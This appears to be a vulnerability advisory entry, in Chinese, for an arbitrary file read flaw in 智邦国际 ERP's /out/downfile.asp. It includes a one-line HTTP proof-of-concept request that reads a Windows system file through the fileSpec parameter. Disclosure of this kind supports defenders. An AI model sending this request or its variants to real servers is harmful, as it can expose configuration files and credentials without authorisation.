---
title: 智邦国际ERP /out/downfile.asp 文件读取漏洞
cve: ''
severity: 中危
type: 文件读取,AI
vendor: ''
product: 智邦国际ERP
published: '2026-07-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/NtgtnhTvGXj9ly8LGpCCXtYzV8HJf2dmJ4vjZBs-iX_IFiBdjY0EzlzMSQa2pC23cTCnczs3Z8LTOHsqS9pgOhkolJAXCmElhjL6-KifmA
references:
- https://gobysec.net/updates#
---

# 智邦国际ERP /out/downfile.asp 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NtgtnhTvGXj9ly8LGpCCXtYzV8HJf2dmJ4vjZBs-iX_IFiBdjY0EzlzMSQa2pC23cTCnczs3Z8LTOHsqS9pgOhkolJAXCmElhjL6-KifmA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：文件读取,AI
- **影响产品**：智邦国际ERP
- **收录日期**：2026-07-24
- **PoC 状态**：Public

## 描述

ERP系统的/out/downfile.asp接口存在任意文件读取漏洞，攻击者可以通过构造特定的请求读取服务器上的任意文件，从而导致敏感信息泄露，例如系统配置文件、用户凭据等。

## PoC

```http
GET /out/downfile.asp?fileSpec=C:/Windows/win.ini HTTP/1.1
```

独立文件：[`pocs/2026/2026_智邦国际erp-out-downfile-asp-文件读取漏洞.http`](../../pocs/2026/2026_智邦国际erp-out-downfile-asp-文件读取漏洞.http)


## 参考链接

- https://gobysec.net/updates#
